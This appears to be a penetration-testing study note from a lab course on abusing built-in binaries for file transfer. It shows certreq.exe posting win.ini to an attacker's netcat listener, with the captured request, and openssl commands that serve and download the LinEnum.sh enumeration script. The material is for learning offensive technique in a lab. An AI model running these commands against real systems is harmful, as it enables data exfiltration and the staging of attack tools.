---
id: 106931af-96ac-4874-ae12-6c640c228d93
created: 2026-04-28T21:16:16
---

- binaries which attacker can use to perform actions beyond og purpose.
- [LOLBAS Project for Windows Binaries](https://lolbas-project.github.io/)
- [GTFOBins for Linux Binaries](https://gtfobins.github.io/)


# LOLBAS
## CertReq.exe
- `/download` `/upload`
- need to listen on port on attack host (netcat)
```powershell
C:\htb> certreq.exe -Post -config http://192.168.49.128:8000/ c:\windows\win.ini
Certificate Request Processor: The operation timed out 0x80072ee2 (WinHttp: 12002 ERROR_WINHTTP_TIMEOUT)

```
### File rcv
```bash
biscuitrescue@htb[/htb]$ sudo nc -lvnp 8000

listening on [any] 8000 ...
connect to [192.168.49.128] from (UNKNOWN) [192.168.49.1] 53819
POST / HTTP/1.1
Cache-Control: no-cache
Connection: Keep-Alive
Pragma: no-cache
Content-Type: application/json
User-Agent: Mozilla/4.0 (compatible; Win32; NDES client 10.0.19041.1466/vb_release_svc_prod1)
Content-Length: 92
Host: 192.168.49.128:8000

; for 16-bit app support
[fonts]
[extensions]
[mci extensions]
[files]
[Mail]
MAPI=1
```

# GTFOBins
- `+file download` `+file upload`
- create cert

## Create certificate
```bash
openssl req -newkey rsa:2048 -nodes -keyout key.pem -x509 -days 365 -out certificate.pem
```
## stand up server
```bash
openssl s_server -quiet -accept 80 -cert certificate.pem -key key.pem < /tmp/LinEnum.sh
```
## Download file
```bash
openssl s_client -connect 10.10.10.32:80 -quiet > LinEnum.sh
```
